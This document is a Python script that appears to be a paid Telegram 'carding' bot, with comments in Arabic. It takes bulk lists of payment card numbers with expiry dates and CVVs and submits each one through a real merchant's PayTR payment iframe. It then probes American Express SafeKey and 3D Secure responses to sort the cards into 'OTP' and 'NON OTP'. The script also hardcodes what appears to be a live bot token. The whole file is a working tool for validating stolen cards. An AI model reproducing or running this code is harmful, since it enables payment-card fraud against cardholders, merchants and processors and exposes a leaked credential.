from requests import Session
from bs4 import BeautifulSoup
import json
import re

def amex(cc):
    try:
        parts = cc.split('|')
        if len(parts) != 4:
            return 'Invalid Format'
        c, mes, ano, cvv = parts
    except Exception as e:
        print(f"Card format error: {e}")
        return 'Invalid Format'
    
    r = Session()

    try:
        # Step 1: Get topfollower page
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'cache-control': 'max-age=0',
            'priority': 'u=0, i',
            'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'document',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'none',
            'sec-fetch-user': '?1',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
        }

        response = r.get(
            'https://www.topfollower.net/create-order/d6c7feb494600a8d2c4c494ea74d3841/',
            headers=headers,
        )
        
        # استخراج iframe URL
        paytr_url = None
        if 'iframe src="' in response.text:
            try:
                paytr_url = response.text.split('iframe src="')[1].split('"')[0]
            except:
                pass
        
        if not paytr_url:
            soup = BeautifulSoup(response.text, 'html.parser')
            iframe = soup.find('iframe')
            if iframe and iframe.get('src'):
                paytr_url = iframe.get('src')
        
        if not paytr_url:
            match = re.search(r'https://www\.paytr\.com/odeme/[^\s"\'>]+', response.text)
            if match:
                paytr_url = match.group(0)
        
        if not paytr_url:
            return 'Error: No iframe found'
        
        # Step 2: Get PayTR iframe
        headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'priority': 'u=0, i',
            'referer': 'https://www.topfollower.net/',
            'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'iframe',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-site': 'cross-site',
            'sec-fetch-storage-access': 'active',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
        }

        response = r.get(paytr_url, headers=headers)
        soup = BeautifulSoup(response.text, "html.parser")
        
        token_match = re.search(r'/odeme/guvenli/([a-f0-9\-]+)', paytr_url)
        if token_match:
            token = token_match.group(1)
        else:
            return 'Error: No Token'
        
        merchant_id = soup.find('input', {'name': 'merchant_id'})['value']
        user_ip = soup.find('input', {'name': 'user_ip'})['value']
        merchant_oid = soup.find('input', {'name': 'merchant_oid'})['value']
        email = soup.find('input', {'name': 'email'})['value']
        payment_amount = soup.find('input', {'name': 'payment_amount'})['value']
        user_address = soup.find('input', {'name': 'user_address'})['value']
        user_name = soup.find('input', {'name': 'user_name'})['value']
        test_mode = soup.find('input', {'name': 'test_mode'})['value']
        currency = soup.find('input', {'name': 'currency'})['value']
        request_exp_date = soup.find('input', {'name': 'request_exp_date'})['value']
        user_basket = soup.find('input', {'name': 'user_basket'})['value']
        user_phone = soup.find('input', {'name': 'user_phone'})['value']
        merchant_ok_url = soup.find('input', {'name': 'merchant_ok_url'})['value']
        merchant_fail_url = soup.find('input', {'name': 'merchant_fail_url'})['value']
        lang = soup.find('input', {'name': 'lang'})['value']
        paytr_token = soup.find('input', {'name': 'paytr_token'})['value']
        debug_on = soup.find('input', {'name': 'debug_on'})['value']
        ptr_url = soup.find('input', {'name': 'ptr_url'})['value']
        max_installment = soup.find('input', {'name': 'max_installment'})['value']
        no_installment = soup.find('input', {'name': 'no_installment'})['value']
        
        try:
            submerchant_id = soup.find('input', {'name': 'submerchant_id'})['value']
        except:
            submerchant_id = ''
        
        # Step 3: POST to /odeme
        headers = {
            'accept': 'application/json, text/plain, */*',
            'accept-encoding': 'gzip, deflate, br, zstd',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'cache-control': 'no-cache',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://www.paytr.com',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': paytr_url,
            'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-storage-access': 'active',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
        }

        data = {
            'merchant_id': merchant_id,
            'merchant_oid': merchant_oid,
            'user_ip': user_ip,
            'user_basket': user_basket,
            'user_name': user_name,
            'user_address': user_address,
            'user_phone': user_phone,
            'email': email,
            'payment_amount': payment_amount,
            'currency': currency,
            'paytr_token': paytr_token,
            'no_installment': no_installment,
            'max_installment': max_installment,
            'submerchant_id': submerchant_id,
            'request_exp_date': request_exp_date,
            'test_mode': test_mode,
            'merchant_ok_url': merchant_ok_url,
            'merchant_fail_url': merchant_fail_url,
            'lang': lang,
            'debug_on': debug_on,
            'ptr_url': ptr_url,
            'ref_url': 'https://www.topfollower.net/',
            'iframe_v2': '1',
            'iframe_odeme': '1',
            'do_3d': '1',
            'cc_owner': 'saad esam',
            'card_number': c,
            'expiry_month': mes,
            'expiry_year': ano,
            'cvv': cvv,
            'installment_count': '0',
        }

        response = r.post('https://www.paytr.com/odeme', headers=headers, data=data)
        json_response = response.json()
        
        # تحليل Response - لو American Express
        if 'safekey' in response.text.lower() or 'americanexpress' in response.text.lower():
            # American Express Flow
            try:
                # استخراج acs-trans-id والـ JWT token
                acs_trans_id = None
                jwt_token = None
                
                if 'data' in json_response:
                    data_str = str(json_response['data'])
                    
                    # محاولة استخراج acs-trans-id
                    acs_match = re.search(r'acs-trans-id["\s:]+([a-f0-9\-]+)', data_str)
                    if acs_match:
                        acs_trans_id = acs_match.group(1)
                    
                    # محاولة استخراج JWT
                    jwt_match = re.search(r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+', data_str)
                    if jwt_match:
                        jwt_token = jwt_match.group(0)
                
                if acs_trans_id and jwt_token:
                    # American Express SafeKey authentication process
                    headers_amex = {
                        'Accept': 'application/json',
                        'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
                        'Authorization': jwt_token,
                        'Cache-Control': 'no-cache',
                        'Connection': 'keep-alive',
                        'Content-Type': 'application/json',
                        'Origin': 'https://safekey-1.americanexpress.com',
                        'Pragma': 'no-cache',
                        'Referer': 'https://safekey-1.americanexpress.com/',
                        'Sec-Fetch-Dest': 'empty',
                        'Sec-Fetch-Mode': 'cors',
                        'Sec-Fetch-Site': 'same-site',
                        'Sec-Fetch-Storage-Access': 'active',
                        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
                        'acs-trans-id': acs_trans_id,
                        'browser-language': 'en',
                        'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
                        'sec-ch-ua-mobile': '?0',
                        'sec-ch-ua-platform': '"Windows"',
                    }
                    
                    response_amex = r.post(
                        'https://skcheckouthydra.americanexpress.com/payments/digital/gravity/v1/authentication/process',
                        headers=headers_amex
                    )
                    
                    # تحليل Response
                    try:
                        amex_data = response_amex.json()
                        # لو في challenge أو OTP
                        if 'challenge' in str(amex_data).lower() or 'otp' in str(amex_data).lower():
                            return 'OTP'
                        elif 'success' in str(amex_data).lower():
                            return 'OTP'
                        else:
                            return 'NON OTP'
                    except:
                        # لو في redirect أو HTML response معناها OTP
                        if response_amex.status_code == 200:
                            return 'OTP'
                        return 'NON OTP'
                else:
                    return 'OTP'  # لو مش قادرين نكمل Amex flow، نفترض OTP
                    
            except Exception as e:
                print(f"Amex flow error: {e}")
                return 'OTP'
        
        # Normal flow (non-Amex)
        headers_get = {
            'accept': 'application/json, text/plain, */*',
            'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
            'priority': 'u=1, i',
            'referer': paytr_url,
            'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-storage-access': 'active',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
        }
        
        response_get = r.get(f'https://www.paytr.com/odeme/api/oos/payment/get/token/{token}', headers=headers_get)
        get_data = response_get.json()
        
        csrf_token = None
        if 'data' in get_data and 'paymentPage' in get_data['data']:
            csrf_token = get_data['data']['paymentPage'].get('csrfToken')
        
        if csrf_token:
            headers_check = {
                'accept': 'application/json, text/plain, */*',
                'accept-encoding': 'gzip, deflate, br, zstd',
                'accept-language': 'en-US,en;q=0.9,ar;q=0.8',
                'cache-control': 'no-cache',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.paytr.com',
                'pragma': 'no-cache',
                'priority': 'u=1, i',
                'referer': paytr_url,
                'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-storage-access': 'active',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
            }
            
            data_check = {
                'pageType': 'iframe',
                'token': token,
                'csrfToken': csrf_token,
                'merchantId': merchant_id,
                'merchantOid': merchant_oid,
                'email': email,
            }
            
            response_check = r.post('https://www.paytr.com/odeme/api/oos/check/payment-status', headers=headers_check, data=data_check)
            check_data = response_check.json()
            
            if check_data.get('status') == 'success' or check_data.get('status') == 'pending':
                return 'OTP'
        
        if json_response.get('status') == 'success':
            data = json_response.get('data', {})
            payment_errors = data.get('paymentErrors', '')
            
            if payment_errors and '3D Secure' in payment_errors:
                return 'OTP'
            elif payment_errors:
                return 'NON OTP'
            else:
                return 'OTP'
        
        elif json_response.get('status') == 'error':
            return 'Card Error'
        
        return 'NON OTP'
        
    except Exception as e:
        print(f"Exception: {e}")
        import traceback
        traceback.print_exc()
        return 'Error'


from telebot import TeleBot
from threading import Thread
from time import sleep

############################################################################
bot = TeleBot('5903751855:AAHUYMh8Dc-sJ6oxYd6GTeSsNnVnWQncv-I')
allowed_ids = [1925720490, 11234560]
##########################################################
st = None
check = None


def chk_message(message, live, dec):
    global st, check
    if check == True:
        bot.reply_to(message, 'عيب كدا يا صاحبي ما انتا اصلا لسا بتفحص اكيد مش هفحص غير مرة واحدة لو عزت تفحص وقف الفحص القديم بي امر /stop')
        return
    print('*' * 60)
    print('Send New CC')
    print('*' * 60)
    message_welc_2 = ''

    visa_list = message.text.split('/cc ')[1] if message.text.startswith('/cc ') else None
    if not visa_list:
        bot.reply_to(message, """
عفوا، يرجى إرسال أمر /cc والفيزات معا                    
""")
        return
    st = True
    check = True
    totalcc = len(visa_list.split())
    cc_list = visa_list.split()
    total = len(cc_list)
    
    #####################################################################
    message_welc = f"""
[LIVE OTP ✅] = [{live}]
[DEC OTP ❌] = [{dec}]
[TOTAL CC]  = [{totalcc}]

WAIT FOR START CHK CC


DEV : @IGFIG
لايقاف فحص الفيزات ارسل /stop
"""
    message_welc_reply = bot.reply_to(message, message_welc)
    ######################################################################
    
    for cc in cc_list:
        if st == False:
            break
        while True:
            try:
                msg = amex(cc)
                if msg == 'OTP':
                    msg = f'{msg} ✅'
                    live += 1
                else:
                    msg = f'NON OTP ❌'
                    dec += 1
                break
            except Exception as e:
                print(f"Error: {e}")
                sleep(10)
                continue
        
        message_welc_2 += f"""{cc} ::: {msg}\n"""
        print(f'{cc} : {msg}')
        bot.edit_message_text(
            chat_id=message.chat.id,
            message_id=message_welc_reply.message_id,
            text=f"""
[LIVE OTP ✅] = [{live}]
[DEC OTP ❌] = [{dec}]
[TOTAL CC]  = [{total}]

{message_welc_2}

DEV : @IGFIG
لايقاف فحص الفيزات ارسل /stop
""")
        total -= 1
        if total == 0:
            bot.reply_to(message, f'تم الانتهاء من فحص {len(cc_list)} من الفيزا متنساش تبعت كلمة حلوة لمبرمج البوت ')
            st = False
            check = False
    sleep(18)


#############################################################################
@bot.message_handler(commands=['cc'])
def mass_amex(message):
    if message.from_user.id not in allowed_ids:
        bot.reply_to(message, 'عفوا البوت مدفوع. لبرمجة بوت مثله كلم @IGFIG')
        return
    live = 0
    dec = 0
    Thread(target=chk_message, args=(message, live, dec)).start()


########################################################
def stop_checking(message):
    global st, check
    if st == False:
        bot.reply_to(message, 'صاحبي ركز انتا اصلا مش بتفحص عشان اوقف عيب كدا انتا كبير مش صغير')
        return
    st = False
    check = False
    bot.reply_to(message, 'تم ايقاف عملية الفحص بنجاح')


@bot.message_handler(commands=['stop'])
def stop(message):
    if message.from_user.id not in allowed_ids:
        bot.reply_to(message, 'عفوا البوت مدفوع. لبرمجة بوت مثله كلم @IGFIG')
        return
    Thread(target=stop_checking, args=(message,)).start()


print("done work bot")
bot.polling()
